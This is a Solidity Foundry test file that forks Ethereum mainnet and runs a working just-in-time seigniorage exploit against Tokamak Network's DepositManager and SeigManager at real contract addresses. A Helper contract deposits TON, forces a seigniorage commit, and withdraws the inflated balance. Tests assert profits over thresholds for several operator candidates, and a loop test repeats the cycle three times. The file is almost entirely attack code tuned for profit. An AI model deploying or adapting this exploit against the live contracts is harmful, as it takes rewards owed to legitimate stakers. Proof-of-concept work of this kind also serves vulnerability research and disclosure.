// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;
import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address,address,uint256) external returns (bool);
}
interface IWTON is IERC20 {
    function swapFromTON(uint256) external returns (bool);
    function swapToTONAndTransfer(address,uint256) external returns (bool);
}
interface IDepositManager {
    function deposit(address layer2, uint256 amount) external returns (bool);
    function deposit(address layer2, address account, uint256 amount) external returns (bool);
    function requestWithdrawal(address layer2, uint256 amount) external returns (bool);
    function processRequests(address layer2, uint256 n, bool receiveTON) external returns (bool);
    function withdrawalRequest(address layer2, address account, uint256 index) external view returns (uint128,uint128,bool);
    function numRequests(address layer2, address account) external view returns (uint256);
    function numPendingRequests(address layer2, address account) external view returns (uint256);
    function getDelayBlocks(address layer2) external view returns (uint256);
}
interface ICoinage is IERC20 { function factor() external view returns (uint256); }
interface ISeigManager {
    function lastSeigBlock() external view returns (uint256);
    function lastCommitBlock(address) external view returns (uint256);
    function paused() external view returns (bool);
    function coinages(address) external view returns (address);
    function commissionRates(address) external view returns (uint256);
    function minimumAmount() external view returns (uint256);
}
interface ICandidate { function updateSeigniorage() external returns (bool); function operator() external view returns (address); }

interface IMissing { function deposit(address,address,uint256) external returns (bool); }

contract Helper {
    address constant TON = 0x2be5e8c109e2197D077D13A82dAead6a9b3433C5;
    address constant WTON = 0xc4A11aaf6ea915Ed7Ac194161d2fC9384F15bff2;
    address constant DM = 0x0b58ca72b12F01FC05F8f252e226f3E2089BD00E;
    address constant SM = 0x0b55a0f463b6DEFb81c6063973763951712D0E5F;
    address constant TOT = 0x47e264ea9b229368aa90c331D3f4CBe0b4c0f01d;
    address public immutable layer2;
    uint256 public coinBal;
    uint256 public gasAttack;
    uint256 public gasClaim;

    constructor(address l2) {
        layer2 = l2;
        IERC20(TON).approve(WTON, type(uint256).max);
        IERC20(WTON).approve(DM, type(uint256).max);
        IERC20(TON).approve(msg.sender, type(uint256).max);
    }
    function giftOperator(uint256 wtonWei) external {
        IMissing(DM).deposit(layer2, ICandidate(layer2).operator(), wtonWei);
    }
    function attack(uint256 tonAmount) external {
        uint256 g = gasleft();
        require(IERC20(TON).transferFrom(msg.sender, address(this), tonAmount), "pull");
        require(IWTON(WTON).swapFromTON(tonAmount), "wrap");
        require(IDepositManager(DM).deposit(layer2, tonAmount * 1e9), "dep");
        require(ICandidate(layer2).updateSeigniorage(), "commit");
        uint256 bal = ICoinage(ISeigManager(SM).coinages(layer2)).balanceOf(address(this));
        coinBal = bal;
        require(IDepositManager(DM).requestWithdrawal(layer2, bal), "req");
        gasAttack = g - gasleft();
    }
    function claim() external returns (uint256 tonOut) {
        uint256 g = gasleft();
        uint256 n = IDepositManager(DM).numPendingRequests(layer2, address(this));
        require(IDepositManager(DM).processRequests(layer2, n, true), "proc");
        tonOut = IERC20(TON).balanceOf(address(this));
        IERC20(TON).transfer(msg.sender, tonOut);
        gasClaim = g - gasleft();
    }
}

contract JitFreshTest is Test {
    address constant TON = 0x2be5e8c109e2197D077D13A82dAead6a9b3433C5;
    address constant WTON = 0xc4A11aaf6ea915Ed7Ac194161d2fC9384F15bff2;
    address constant DM = 0x0b58ca72b12F01FC05F8f252e226f3E2089BD00E;
    address constant SM = 0x0b55a0f463b6DEFb81c6063973763951712D0E5F;
    address constant TOT = 0x47e264ea9b229368aa90c331D3f4CBe0b4c0f01d;
    address constant L2 = 0xf3B17FDB808c7d0Df9ACd24dA34700ce069007DF;
    address constant L2_06D3 = 0x06D34f65869Ec94B3BA8c0E08BCEb532f65005E2;
    address constant L2_3610 = 0x36101b31e74c5E8f9a9cec378407Bbb776287761;
    address constant L2_C42C = 0xC42cCb12515b52B59c02eEc303c887C8658f5854;
    address constant L2_0F42 = 0x0F42D1C40b95DF7A1478639918fc358B4aF5298D;
    address constant WHALE = 0x2520CD65BAa2cEEe9E6Ad6EBD3F45490C42dd303;
    uint256 constant PIN = 26746640;
    function setUp() public { vm.createSelectFork("mainnet", PIN); }

    function _run(address l2, uint256 tonAmount, bool gift) internal returns (uint256 netTon, uint256 attackGas, uint256 claimGas, uint256 deployGas) {
        uint256 g = gasleft();
        Helper h = new Helper(l2);
        deployGas = g - gasleft();
        if (gift) {
            // attacker supplies tiny WTON to helper; fund via whale WTON? Use TON wrap into helper first
            // Use whale WTON directly to test minimal; in production attacker wraps 1 wei raw? needs WTON.
            vm.prank(WHALE); IERC20(WTON).transfer(address(h), 1000000);
            h.giftOperator(1000000);
        }
        vm.prank(WHALE); IERC20(TON).transfer(address(this), tonAmount);
        IERC20(TON).approve(address(h), tonAmount);
        h.attack(tonAmount);
        attackGas = h.gasAttack();
        uint256 coinBal = h.coinBal();
        emit log_named_uint("coin_balance_after_commit", coinBal);
        uint256 idx = IDepositManager(DM).numRequests(l2, address(h)) - 1;
        (uint128 wb, uint128 reqAmt, bool processed) = IDepositManager(DM).withdrawalRequest(l2, address(h), idx);
        require(!processed && reqAmt == coinBal, "req mismatch");
        uint256 delay = uint256(wb) - block.number;
        emit log_named_uint("delay_blocks", delay);
        vm.roll(uint256(wb) + 1);
        uint256 tonBefore = IERC20(TON).balanceOf(address(this));
        h.claim();
        claimGas = h.gasClaim();
        uint256 tonAfter = IERC20(TON).balanceOf(address(this));
        // we funded exactly tonAmount from whale; measure profit relative to tonAmount
        netTon = tonAfter + tonAmount > 0 ? (tonAfter - tonAmount) : 0;
        // Actually tonBefore includes leftover? We transferred exactly tonAmount to this then approved helper which pulled it all.
        netTon = tonAfter - tonAmount;
        emit log_named_uint("ton_out", tonAfter);
        emit log_named_uint("net_profit_ton_wei", netTon);
    }

    function test_tokamak1_2500() public {
        (uint256 netTon, uint256 ag, uint256 cg, uint256 dg) = _run(L2, 2500 ether, false);
        emit log_named_uint("attack_gas", ag); emit log_named_uint("claim_gas", cg); emit log_named_uint("deploy_gas", dg);
        assertGt(netTon, 180 ether);
    }
    function test_tokamak1_500() public {
        (uint256 netTon, uint256 ag, uint256 cg, uint256 dg) = _run(L2, 500 ether, false);
        emit log_named_uint("attack_gas", ag); emit log_named_uint("claim_gas", cg); emit log_named_uint("deploy_gas", dg);
        emit log_named_uint("net_profit_ton_wei", netTon);
        assertGt(netTon, 20 ether);
    }
    function test_06D3_500() public {
        (uint256 netTon, uint256 ag, uint256 cg, uint256 dg) = _run(L2_06D3, 500 ether, false);
        emit log_named_uint("attack_gas", ag); emit log_named_uint("claim_gas", cg); emit log_named_uint("deploy_gas", dg);
        assertGt(netTon, 50 ether);
    }
    function test_3610_500_gift1() public {
        (uint256 netTon, uint256 ag, uint256 cg, uint256 dg) = _run(L2_3610, 500 ether, true);
        emit log_named_uint("attack_gas", ag); emit log_named_uint("claim_gas", cg); emit log_named_uint("deploy_gas", dg);
        assertGt(netTon, 40 ether);
    }
    function test_C42C_500() public {
        (uint256 netTon, uint256 ag, uint256 cg, uint256 dg) = _run(L2_C42C, 500 ether, false);
        emit log_named_uint("attack_gas", ag); emit log_named_uint("claim_gas", cg); emit log_named_uint("deploy_gas", dg);
        assertGt(netTon, 30 ether);
    }
}

contract JitLoopTest is Test {
    address constant TON = 0x2be5e8c109e2197D077D13A82dAead6a9b3433C5;
    address constant WTON = 0xc4A11aaf6ea915Ed7Ac194161d2fC9384F15bff2;
    address constant DM = 0x0b58ca72b12F01FC05F8f252e226f3E2089BD00E;
    address constant SM = 0x0b55a0f463b6DEFb81c6063973763951712D0E5F;
    address constant L2 = 0xf3B17FDB808c7d0Df9ACd24dA34700ce069007DF;
    address constant WHALE = 0x2520CD65BAa2cEEe9E6Ad6EBD3F45490C42dd303;
    uint256 constant PIN = 26746640;
    function setUp() public { vm.createSelectFork("mainnet", PIN); }
    function test_three_cycles_tokamak1_2500() public {
        Helper h = new Helper(L2);
        uint256 A = 2500 ether;
        vm.prank(WHALE); IERC20(TON).transfer(address(this), A);
        IERC20(TON).approve(address(h), type(uint256).max);
        uint256 totalProfit;
        for (uint256 c=1; c<=3; c++) {
            uint256 beforeTon = IERC20(TON).balanceOf(address(this));
            uint256 dep = beforeTon;
            h.attack(dep);
            uint256 coinBal = h.coinBal();
            uint256 idx = IDepositManager(DM).numRequests(L2, address(h)) - 1;
            (uint128 wb,,) = IDepositManager(DM).withdrawalRequest(L2, address(h), idx);
            vm.roll(uint256(wb) + 1);
            h.claim();
            uint256 afterTon = IERC20(TON).balanceOf(address(this));
            uint256 profit = afterTon - dep;
            totalProfit += profit;
            emit log_named_uint("cycle", c);
            emit log_named_uint("deposit_ton_wei", dep);
            emit log_named_uint("profit_ton_wei", profit);
            emit log_named_uint("attack_gas", h.gasAttack());
            emit log_named_uint("claim_gas", h.gasClaim());
        }
        emit log_named_uint("total_profit_ton_wei", totalProfit);
    }
}
